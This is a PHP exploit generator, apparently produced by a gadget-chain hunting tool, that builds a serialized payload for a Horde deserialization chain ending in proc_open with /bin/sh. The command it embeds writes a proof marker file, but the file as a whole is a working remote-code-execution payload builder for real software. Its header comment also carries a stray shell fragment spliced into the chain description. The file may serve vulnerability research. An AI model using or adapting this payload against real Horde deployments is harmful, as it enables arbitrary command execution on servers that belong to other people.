<?php
/**
 * PHP deserialization-chain payload generator
 * project: horde  chain: rce-3
 * chain: RCE-3: Horde_Auth_Passwd::__destruct concat -> Horde_CssMinify::__toString -> CssParser::_minify call_user_func(import) -> [Uglifyjs, 'minify'] -> Cmdline::runCmd -> proc_open. set -u cd "$(dirname "$0")/../.."
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-3.php > payload.ser
 */

namespace {
#[\AllowDynamicProperties]
class Horde_Auth_Passwd {
    public $_capabilities;
    public $_params;
    public $_credentials;
    public $_logger;
    public $_history_api;
    public $_lock_api;
    public $_error;
    public $_users;
    public $_groups;
    public $_fplock;
    public $_locked;
    public $_exclude;
}

#[\AllowDynamicProperties]
class Horde_CssMinify_CssParser {
    public $_data;
    public $_opts;
}

#[\AllowDynamicProperties]
class Horde_JavascriptMinify_Uglifyjs {
    public $_data;
    public $_opts;
    public $_sourcemap;
}

#[\AllowDynamicProperties]
class Horde_Log_Logger {
    public $p0;
    public $p1;
    public $p2;
}

#[\AllowDynamicProperties]
class Horde_Log_Handler_Null {
    public $_options;
    public $_filters;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Horde_Auth_Passwd'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00*\x00_capabilities", "\x00*\x00_params", "\x00*\x00_credentials", "\x00*\x00_logger", "\x00*\x00_history_api", "\x00*\x00_lock_api", "\x00*\x00_error", "\x00*\x00_users", "\x00*\x00_groups", "\x00*\x00_fplock", "\x00*\x00_locked", "\x00*\x00_exclude"];
setp($v1, "_capabilities", ["list" => true, "authenticate" => true]);
setp($v1, "_params", ["filename" => "/tmp/hunt-x", "lock" => true]);
setp($v1, "_credentials", ["change" => false, "credentials" => [], "expire" => null, "userId" => ""]);
setp($v1, "_logger", null);
setp($v1, "_history_api", null);
setp($v1, "_lock_api", null);
setp($v1, "_error", null);
$v18 = (new \ReflectionClass('Horde_CssMinify_CssParser'))->newInstanceWithoutConstructor();
$v18->__props = ["\x00*\x00_data", "\x00*\x00_opts"];
setp($v18, "_data", ["file:///data/phpggc-hunt/projects/horde/expand/gen/../../vendor/horde/cssminify/test/unit/fixtures/with-imports.css" => "/data/phpggc-hunt/projects/horde/expand/gen/../../vendor/horde/cssminify/test/unit/fixtures/with-imports.css"]);
$v23 = (new \ReflectionClass('Horde_JavascriptMinify_Uglifyjs'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00*\x00_data", "\x00*\x00_opts", "\x00*\x00_sourcemap"];
setp($v23, "_data", []);
$v28 = (new \ReflectionClass('Horde_Log_Logger'))->newInstanceWithoutConstructor();
$v28->__props = [0, 1, 2];
setp($v28, "p0", 1);
setp($v28, "p1", []);
$v32 = (new \ReflectionClass('Horde_Log_Handler_Null'))->newInstanceWithoutConstructor();
$v32->__props = ["\x00*\x00_options", "\x00*\x00_filters"];
setp($v32, "_options", ["ident" => ""]);
setp($v32, "_filters", []);
setp($v28, "p2", [0 => $v32]);
setp($v23, "_opts", ["uglifyjs" => "/bin/sh", "cmdline" => "-c 'printf %s '\\''HUNT_X_RCE3'\\'' > '\\''/data/phpggc-hunt/projects/horde/expand/gen/../../expand/proof/rce-3.txt'\\'''", "logger" => $v28]);
setp($v23, "_sourcemap", null);
$v38 = (new \ReflectionClass('Horde_Log_Logger'))->newInstanceWithoutConstructor();
$v38->__props = [0, 1, 2];
setp($v38, "p0", 1);
setp($v38, "p1", []);
$v42 = (new \ReflectionClass('Horde_Log_Handler_Null'))->newInstanceWithoutConstructor();
$v42->__props = ["\x00*\x00_options", "\x00*\x00_filters"];
setp($v42, "_options", ["ident" => ""]);
setp($v42, "_filters", []);
setp($v38, "p2", [0 => $v42]);
setp($v18, "_opts", ["import" => [0 => $v23, 1 => "minify"], "logger" => $v38]);
setp($v1, "_users", ["hunt" => $v18]);
setp($v1, "_groups", []);
setp($v1, "_fplock", null);
setp($v1, "_locked", true);
setp($v1, "_exclude", [0 => "root", 1 => "daemon", 2 => "bin", 3 => "sys", 4 => "sync", 5 => "games", 6 => "man", 7 => "lp", 8 => "mail", 9 => "news", 10 => "uucp", 11 => "proxy", 12 => "postgres", 13 => "www-data", 14 => "backup", 15 => "operator", 16 => "list", 17 => "irc", 18 => "gnats", 19 => "nobody", 20 => "identd", 21 => "sshd", 22 => "gdm", 23 => "postfix", 24 => "mysql", 25 => "cyrus", 26 => "ftp"]);

echo hunt_ws($v1);
}
